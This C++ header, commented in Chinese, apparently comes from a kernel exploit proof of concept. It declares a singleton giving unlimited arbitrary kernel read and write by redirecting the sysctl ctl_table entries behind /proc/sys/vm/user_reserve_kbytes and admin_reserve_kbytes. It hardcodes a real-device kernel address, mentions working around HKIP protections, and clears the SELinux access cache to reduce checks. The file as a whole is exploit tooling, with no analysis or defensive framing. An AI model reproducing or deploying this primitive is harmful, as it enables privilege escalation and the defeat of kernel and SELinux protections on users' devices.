//构造后不耗槽、无限次零寄生读写原语
#pragma once
#include "../prim/prim.h"

class Print;

class Prim2 {
public:
    static Prim2& getInstance() {
        static Prim2 instance;
        return instance;
    }
    Prim2(const Prim2&) = delete;
    Prim2& operator=(const Prim2&) = delete;
    Prim2(Prim2&&) = delete;
    Prim2& operator=(Prim2&&) = delete;
    //读写原语
    //都是运行时值，调用者需确保addr8字节对齐，否则崩溃
    void read_rt(unsigned long addr, std::vector<unsigned long> &data, unsigned long n, bool quiet = false);
    //都是运行时值，调用者需确保addr8字节对齐，否则崩溃
    void write_rt(unsigned long addr, unsigned long val, bool quiet = false);
    void cleanup_leak();//POC 收尾默认还原被改的 ctl_table（XYAO_KEEP_LEAK=1 时跳过调用）
    // 给即将 exec 的子进程关闭继承的 sysctl 读写 fd，避免 kRW 被带出父进程。
    void close_leak_fds();
private:
    Prim2();
    ~Prim2();
    void check_addr(unsigned long addr);//可通过环境变量SKIP_ADDR_GUARD = 1跳过
    void write_rt_nolock(unsigned long addr, unsigned long val, Print &print, bool quiet = false);//用于read_link和write_link内部，避免read_link持锁调用write_link又持同一把锁
    void clear_avc();//用系统调用清空avc
    int fd_user = -1, fd_admin = -1;//运行期间一直打开fd，尽量减少SELinux检查（每次触发原语，只剩write()检查）
    std::mutex rw_mtx{};//读写原语必须是原子操作
};

//真机地址。此原语用于真机仅有防御机制（HKIP相关），无需也难以在qemu跑
inline unsigned long LINK_UserReserveKbytes_DATA = 0xffffffc012fa68b0; // vm_table 的 user_reserve_kbytes .data 字段
inline unsigned long LINK_AdminReserveKbytes_DATA = LINK_UserReserveKbytes_DATA + 64; //admin紧随其后，直接加sizeof(ctl_table)
constexpr char* PATH_USER = (char*)"/proc/sys/vm/user_reserve_kbytes";
constexpr char* PATH_ADMIN = (char*)"/proc/sys/vm/admin_reserve_kbytes";
